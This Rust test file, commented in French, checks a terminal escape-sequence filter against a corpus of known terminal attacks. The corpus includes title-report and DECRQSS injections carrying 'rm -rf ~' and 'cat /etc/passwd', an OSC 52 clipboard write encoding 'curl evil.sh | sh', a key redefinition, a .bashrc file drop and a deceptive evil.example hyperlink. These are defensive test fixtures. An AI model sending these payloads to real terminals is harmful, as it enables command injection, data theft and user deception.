//! Corpus d'attaques connues. Pour chacune : la sortie respecte les
//! invariants, ne contient pas la charge dangereuse, et au moins un événement
//! est produit (jamais de blocage silencieux).

mod commun;

use commun::*;
use filtre_vt::{Categorie, Filtre, Genre, Gravite, ModeHyperliens, Politique, Requete};

struct Attaque {
    nom: &'static str,
    octets: &'static [u8],
    /// Fragments qui ne doivent jamais apparaître dans la sortie.
    interdits: &'static [&'static [u8]],
    /// Catégorie attendue parmi les événements.
    attendu: fn(&Categorie) -> bool,
}

const CORPUS: &[Attaque] = &[
    Attaque {
        nom: "titre réinjecté (CVE-2003-0063 et suivantes)",
        octets: b"\x1b]2;;rm -rf ~;\n\x07\x1b[21t",
        interdits: &[b"\x1b[21t", b"\n"],
        attendu: |c| *c == Categorie::RapportTitre,
    },
    Attaque {
        nom: "étiquette d'icône réinjectée",
        octets: b"\x1b]1;id\r\x07\x1b[20t",
        interdits: &[b"\x1b[20t", b"\r"],
        attendu: |c| *c == Categorie::RapportTitre,
    },
    Attaque {
        nom: "DECRQSS (CVE-2008-2383)",
        octets: b"\x1bP$q\x1b[0;cat /etc/passwd\nm\x1b\\",
        interdits: &[b"\x1bP", b"$q"],
        attendu: |c| *c == Categorie::Decrqss,
    },
    Attaque {
        nom: "DECRQSS SGR simple",
        octets: b"\x1bP$qm\x1b\\",
        interdits: &[b"\x1bP"],
        attendu: |c| *c == Categorie::Decrqss,
    },
    Attaque {
        nom: "OSC 52 écriture presse-papiers",
        octets: b"\x1b]52;c;Y3VybCBldmlsLnNoIHwgc2gK\x07",
        interdits: &[b"]52"],
        attendu: |c| matches!(c, Categorie::PressePapiersEcriture { .. }),
    },
    Attaque {
        nom: "OSC 52 lecture presse-papiers (exfiltration)",
        octets: b"\x1b]52;c;?\x1b\\",
        interdits: &[b"]52"],
        attendu: |c| *c == Categorie::PressePapiersLecture,
    },
    Attaque {
        nom: "Trojan Source : bidi dans le titre",
        octets: "\x1b]0;facture\u{202E}fdp.exe\u{2066}\x07".as_bytes(),
        interdits: &["\u{202E}".as_bytes(), "\u{2066}".as_bytes(), b"\x1b]0"],
        attendu: |_| true, // titre remonté en événement, jamais transmis
    },
    Attaque {
        nom: "usurpation du nom de la fenêtre",
        octets: b"\x1b]2;root@banque-prod\x07\x1b]0;sudo: mot de passe\x1b\\",
        interdits: &[b"\x1b]2", b"\x1b]0", b"banque"],
        attendu: |_| true,
    },
    Attaque {
        nom: "pile de titres",
        octets: b"\x1b[22;0t\x1b]2;faux\x07\x1b[23;0t",
        interdits: &[b"[22", b"[23", b"faux"],
        attendu: |c| *c == Categorie::PileTitres,
    },
    Attaque {
        nom: "XTVERSION : version exacte pour cibler une faille",
        octets: b"\x1b[>q\x1b[>0q",
        interdits: &[b">q", b">0q"],
        attendu: |c| *c == Categorie::Requete(Requete::Xtversion),
    },
    Attaque {
        nom: "DA3 : identifiant d'unité (traçage)",
        octets: b"\x1b[=c\x1b[=0c",
        interdits: &[b"=c", b"=0c"],
        attendu: |c| *c == Categorie::Requete(Requete::Da3),
    },
    Attaque {
        nom: "état, position et taille de la fenêtre / de l'écran",
        octets: b"\x1b[11t\x1b[13t\x1b[13;2t\x1b[14;2t\x1b[15t\x1b[19t",
        interdits: &[b"t"],
        attendu: |c| matches!(c, Categorie::Requete(_)),
    },
    Attaque {
        nom: "DECRQPSR / DECRQTSR / DECREQTPARM / DECID",
        octets: b"\x1b[1$w\x1b[2$w\x1b[1$u\x1b[x\x1bZ",
        interdits: &[b"$w", b"$u", b"[x", b"\x1bZ"],
        attendu: |c| matches!(c, Categorie::Requete(_)),
    },
    Attaque {
        nom: "XTQMODKEYS / XTSMGRAPHICS / DSR privés",
        octets: b"\x1b[?4m\x1b[?1;1;0S\x1b[?15n\x1b[?996n",
        interdits: &[b"?4m", b"S", b"?15n", b"?996n"],
        attendu: |c| matches!(c, Categorie::Requete(_)),
    },
    Attaque {
        nom: "palette : lecture et texte rendu invisible",
        octets:
            b"\x1b]4;0;?\x07\x1b]10;rgb:00/00/00\x07\x1b]11;rgb:00/00/00\x07\x1b]4;7;#000000\x1b\\",
        interdits: &[b"\x1b]4", b"\x1b]10", b"\x1b]11"],
        attendu: |c| *c == Categorie::Requete(Requete::Palette),
    },
    Attaque {
        nom: "C1 8 bits : CSI 21 t via 0x9B brut",
        octets: b"\x9b21t",
        interdits: &[b"\x9b", b"\x1b["],
        attendu: |_| true,
    },
    Attaque {
        nom: "C1 encodé UTF-8 : OSC via U+009D",
        octets: b"\xc2\x9d52;c;?\xc2\x9c",
        interdits: &["\u{9d}".as_bytes(), b"\x1b]"],
        attendu: |_| true,
    },
    Attaque {
        nom: "ENQ / answerback",
        octets: b"\x05\x05",
        interdits: &[b"\x05"],
        attendu: |c| *c == Categorie::Enq,
    },
    Attaque {
        nom: "DECRQCRA : lecture de l'écran",
        octets: b"\x1b[1;1;1;1;24;80*y",
        interdits: &[b"*y"],
        attendu: |c| *c == Categorie::LectureEcran,
    },
    Attaque {
        nom: "OSC 50 police (CVE-2022-45063)",
        octets: b"\x1b]50;i\x1b[21t\x07",
        interdits: &[b"]50", b"[21t"],
        attendu: |c| *c == Categorie::RapportTitre,
    },
    Attaque {
        nom: "OSC 50 requête de police",
        octets: b"\x1b]50;?\x07",
        interdits: &[b"]50"],
        attendu: |c| *c == Categorie::Police,
    },
    Attaque {
        nom: "passthrough tmux contenant OSC 52",
        octets: b"\x1bPtmux;\x1b\x1b]52;c;?\x07\x1b\\",
        interdits: &[b"]52", b"\x1bP"],
        attendu: |c| *c == Categorie::DcsNonAutorisee,
    },
    Attaque {
        nom: "DECUDK : redéfinition de touche",
        octets: b"\x1bP0|17/726d202d7266207e0a\x1b\\",
        interdits: &[b"\x1bP", b"|17"],
        attendu: |c| *c == Categorie::DcsNonAutorisee,
    },
    Attaque {
        nom: "XTGETTCAP",
        octets: b"\x1bP+q636f6c6f7273\x1b\\",
        interdits: &[b"\x1bP"],
        attendu: |c| *c == Categorie::Xtgettcap,
    },
    Attaque {
        nom: "graphismes kitty",
        octets: b"\x1b_Ga=T,f=100;iVBORw0KGgo=\x1b\\",
        interdits: &[b"\x1b_"],
        attendu: |c| *c == Categorie::GraphismeKitty,
    },
    Attaque {
        nom: "iTerm2 téléchargement de fichier",
        octets: b"\x1b]1337;File=name=LmJhc2hyYw==;size=10:ZWNobyBwd25lZAo=\x07",
        interdits: &[b"1337"],
        attendu: |c| matches!(c, Categorie::TransfertProprietaire { nom_fichier: Some(n), .. } if n == ".bashrc"),
    },
    Attaque {
        nom: "iTerm2 copie presse-papiers",
        octets: b"\x1b]1337;Copy=:aGk=\x07",
        interdits: &[b"1337"],
        attendu: |c| matches!(c, Categorie::TransfertProprietaire { .. }),
    },
    Attaque {
        nom: "kitty transfert de fichier",
        octets: b"\x1b]5113;ac=send;id=x\x1b\\",
        interdits: &[b"5113"],
        attendu: |c| matches!(c, Categorie::TransfertProprietaire { .. }),
    },
    Attaque {
        nom: "ESC dans un titre : l'OSC est tronqué, le rapport bloqué",
        octets: b"\x1b]0;a\x1b[21tb\x07",
        interdits: &[b"[21t"],
        attendu: |c| *c == Categorie::RapportTitre,
    },
    Attaque {
        nom: "hyperlien trompeur",
        octets: b"\x1b]8;;https://evil.example/\x07https://banque.fr\x1b]8;;\x07",
        interdits: &[b"]8;", b"evil"],
        attendu: |_| true,
    },
    Attaque {
        nom: "redimensionnement / déplacement de fenêtre",
        octets: b"\x1b[8;9999;9999t\x1b[3;-1;-1t\x1b[2t",
        interdits: &[b"t"],
        attendu: |c| *c == Categorie::ControleFenetre,
    },
    Attaque {
        nom: "suivi de surbrillance souris (bloque xterm)",
        octets: b"\x1b[?1001h",
        interdits: &[b"1001"],
        attendu: |c| matches!(c, Categorie::ModeNonAutorise { .. }),
    },
    Attaque {
        nom: "mode contrôleur d'imprimante",
        octets: b"\x1b[5isecret\x1b[4i",
        interdits: &[b"5i", b"4i"],
        attendu: |c| *c == Categorie::ImpressionMedia,
    },
    Attaque {
        nom: "S8C1T : réponses en C1 8 bits",
        octets: b"\x1b G",
        interdits: &[b"\x1b G"],
        attendu: |c| *c == Categorie::EscNonAutorisee,
    },
    Attaque {
        nom: "DA1 : empreinte du terminal",
        octets: b"\x1b[c\x1b[>0c",
        interdits: &[b"c"],
        attendu: |c| matches!(c, Categorie::Requete(Requete::Da1 | Requete::Da2)),
    },
    Attaque {
        nom: "requête de couleur d'arrière-plan",
        octets: b"\x1b]11;?\x1b\\",
        interdits: &[b"]11"],
        attendu: |c| *c == Categorie::Requete(Requete::Couleur),
    },
    Attaque {
        nom: "OSC 7 d'un autre hôte",
        octets: b"\x1b]7;file://attaquant.example/etc\x07",
        interdits: &[b"]7", b"attaquant"],
        attendu: |_| true, // remonté en DossierCourant, voir test dédié
    },
    Attaque {
        nom: "OSC 133 : fausse fin de commande",
        octets: b"\x1b]133;D;0\x07\x1b]133;A\x07",
        interdits: &[b"]133"],
        attendu: |_| true,
    },
];

/// Attaques qui ne sont pas des requêtes du profil standard : rien ne doit
/// passer même avec toutes les options assouplies.
fn tout_assoupli() -> Politique {
    Politique {
        presse_papiers_ecriture: false, // OSC 52 en écriture est un choix explicite
        notifications: true,
        sixel: true,
        hyperliens: ModeHyperliens::Transmettre,
        ..Politique::standard()
    }
}

#[test]
fn corpus_complet_un_bloc_et_octet_par_octet() {
    for a in CORPUS {
        for (mode, s) in [
            ("un bloc", strict(a.octets)),
            (
                "octet par octet",
                octet_par_octet(Politique::strict(), a.octets),
            ),
        ] {
            verifier_invariants(&s.octets);
            for i in a.interdits {
                assert!(
                    !contient(&s.octets, i),
                    "[{}] ({mode}) fragment interdit {:?} dans {:?}",
                    a.nom,
                    String::from_utf8_lossy(i),
                    String::from_utf8_lossy(&s.octets)
                );
            }
            assert!(
                !s.evenements.is_empty(),
                "[{}] ({mode}) aucun événement : blocage silencieux",
                a.nom
            );
            let cats = categories(&s);
            if !cats.is_empty() {
                assert!(
                    cats.iter().any(a.attendu),
                    "[{}] ({mode}) catégorie attendue absente : {cats:?}",
                    a.nom
                );
            }
        }
    }
}

#[test]
fn corpus_ne_passe_jamais_en_profil_standard() {
    // Même assoupli, aucune attaque hors requêtes du profil standard ne
    // passe (DA1 est la seule requête du corpus admise en standard ; les
    // hyperliens transmis sont couverts par leur propre test).
    for a in CORPUS
        .iter()
        .filter(|a| !a.nom.starts_with("DA1") && !a.nom.starts_with("hyperlien"))
    {
        for (mode, s) in [
            ("un bloc", avec(tout_assoupli(), a.octets)),
            (
                "octet par octet",
                octet_par_octet(tout_assoupli(), a.octets),
            ),
        ] {
            verifier_invariants(&s.octets);
            for i in a.interdits {
                assert!(!contient(&s.octets, i), "[{}] standard ({mode})", a.nom);
            }
            assert!(!s.evenements.is_empty(), "[{}] standard ({mode})", a.nom);
        }
    }
}

#[test]
fn da1_seule_reponse_admise_en_standard() {
    let s = avec(Politique::standard(), b"\x1b[c\x1b[>0c");
    assert_eq!(s.octets, b"\x1b[c\x1b[>c");
}

#[test]
fn trojan_titre_remonte_nettoye_jamais_transmis() {
    let s = strict("\x1b]0;facture\u{202E}fdp.exe\x07".as_bytes());
    assert!(s.octets.is_empty());
    assert_eq!(s.evenements.len(), 1);
    assert_eq!(s.evenements[0].gravite, Gravite::Info);
    assert!(matches!(
        &s.evenements[0].genre,
        Genre::TitreIgnore { texte, retires: 1, .. } if texte == "facturefdp.exe"
    ));
}

#[test]
fn osc7_autre_hote_remonte_avec_son_hote() {
    // L'application compare l'hôte à celui de la connexion et rejette.
    let s = avec(
        Politique::standard(),
        b"\x1b]7;file://attaquant.example/home/victime\x07",
    );
    assert!(s.octets.is_empty());
    assert_eq!(
        s.evenements[0].genre,
        Genre::DossierCourant {
            hote: Some("attaquant.example".into()),
            chemin: "/home/victime".into()
        }
    );
    // Chemin piégé (contrôle, bidi) : bloqué plutôt qu'altéré.
    for e in [
        &b"\x1b]7;file://h/tmp/%1B[21t\x07"[..],
        b"\x1b]7;file://h/tmp/%E2%80%AEgpj.sh\x07",
        b"\x1b]7;file://h/tmp/a%00b\x07",
    ] {
        let s = strict(e);
        assert!(s.octets.is_empty());
        assert_eq!(categories(&s), vec![Categorie::IntegrationShell]);
    }
}

#[test]
fn osc133_jamais_transmis_remonte_structure() {
    let s = avec(Politique::standard(), b"\x1b]133;D;130\x07");
    assert!(s.octets.is_empty());
    assert_eq!(
        s.evenements[0].genre,
        Genre::MarqueShell {
            marque: filtre_vt::Marque::FinCommande,
            code_sortie: Some(130)
        }
    );
}

#[test]
fn inondation_de_requetes_plafonnee() {
    // Un serveur tente de faire « taper » des milliers de réponses.
    let e = b"\x1b[6n".repeat(10_000);
    for (mode, s) in [
        ("un bloc", avec(Politique::standard(), &e)),
        (
            "octet par octet",
            octet_par_octet(Politique::standard(), &e),
        ),
    ] {
        let transmises = s.octets.windows(4).filter(|w| *w == b"\x1b[6n").count();
        assert_eq!(transmises, 32, "{mode}");
        assert_eq!(alertes(&s), 1, "{mode}");
        let bloquees: usize = s
            .evenements
            .iter()
            .filter_map(|e| match e.genre {
                Genre::RequetesLimitees { nombre, .. } => Some(nombre),
                _ => None,
            })
            .sum();
        assert_eq!(bloquees, 10_000 - 32, "{mode}");
    }
}

#[test]
fn inondation_sur_plusieurs_tranches() {
    // Requêtes noyées dans du remplissage : au plus 32 par tranche.
    let mut morceau = vec![b' '; 4096 - 400];
    morceau.extend(b"\x1b[c".repeat(400 / 3));
    let e = morceau.repeat(64); // 256 Kio = 4 tranches
    let s = avec(Politique::standard(), &e);
    let transmises = s.octets.windows(3).filter(|w| *w == b"\x1b[c").count();
    assert_eq!(transmises, 4 * 32);
    // Un seul appel : un seul événement agrégé, en Alerte.
    assert_eq!(alertes(&s), 1);
    // Un appel par tranche : une alerte par tranche franchie.
    let mut f = Filtre::new(Politique::standard());
    let mut n = 0;
    for t in e.chunks(filtre_vt::TRANCHE_DEBIT as usize) {
        n += alertes(&f.traiter(t));
    }
    assert_eq!(n, 4);
}

#[test]
fn requetes_suspendues_pendant_mot_de_passe() {
    let mut f = Filtre::new(Politique::standard());
    f.suspendre_requetes(true);
    // Pendant la saisie sudo, le serveur tente d'injecter des réponses.
    let s = f.traiter(b"[sudo] password: \x1b[6n\x1b[c\x1b[?u\x1b[18t\x1b[?2026$p");
    assert_eq!(s.octets, b"[sudo] password: ");
    assert!(
        s.evenements
            .iter()
            .any(|e| e.genre == Genre::RequetesSuspendues { nombre: 5 })
    );
    assert_eq!(alertes(&s), 0);
    f.suspendre_requetes(false);
    assert_eq!(f.traiter(b"\x1b[6n").octets, b"\x1b[6n");
}

#[test]
fn sequences_coupees_a_toutes_les_positions() {
    let attaques: &[&[u8]] = &[
        b"\x1b[21t",
        b"\x1b]52;c;?\x07",
        b"\x1bP$qm\x1b\\",
        b"\x1b]2;titre\xe2\x80\xae\x1b\\",
        b"\x1b_Gabc\x1b\\",
    ];
    for a in attaques {
        let reference = strict(a);
        for coupe in 0..=a.len() {
            let mut f = Filtre::default();
            let mut s1 = f.traiter(&a[..coupe]);
            let s2 = f.traiter(&a[coupe..]);
            s1.octets.extend(s2.octets);
            s1.evenements.extend(s2.evenements);
            assert_eq!(s1.octets, reference.octets, "coupe {coupe}");
            assert_eq!(
                categories(&s1),
                categories(&reference),
                "coupe {coupe} de {:?}",
                String::from_utf8_lossy(a)
            );
        }
    }
}

#[test]
fn osc_geant_non_termine_memoire_bornee() {
    let mut f = Filtre::default();
    let morceau = vec![b'A'; 64 * 1024];
    f.traiter(b"\x1b]52;c;");
    for _ in 0..32 {
        // 2 Mio sans terminateur : pas de croissance (tampon vte borné).
        let s = f.traiter(&morceau);
        assert!(s.octets.is_empty());
    }
    let s = f.traiter(b"\x07ok");
    assert_eq!(s.octets, b"ok");
    let e = &s.evenements[0];
    assert_eq!(e.position, 0);
    assert_eq!(e.gravite, Gravite::Alerte);
    match &e.genre {
        Genre::SequenceBloquee {
            categorie: Categorie::PressePapiersEcriture { taille_estimee },
            longueur,
            octets,
        } => {
            assert!(*taille_estimee > 1_000_000);
            assert_eq!(*longueur, 7 + 32 * 64 * 1024 + 1);
            assert_eq!(octets.len(), filtre_vt::APERCU_MAX);
        }
        autre => panic!("{autre:?}"),
    }
}

#[test]
fn csi_parametres_geants() {
    let mut e = b"\x1b[".to_vec();
    e.extend(std::iter::repeat_n(b'9', 100_000));
    e.push(b'A');
    let s = strict(&e);
    // Paramètre saturé à 65535 : déplacement de curseur, inoffensif.
    assert_eq!(s.octets, b"\x1b[65535A");
}
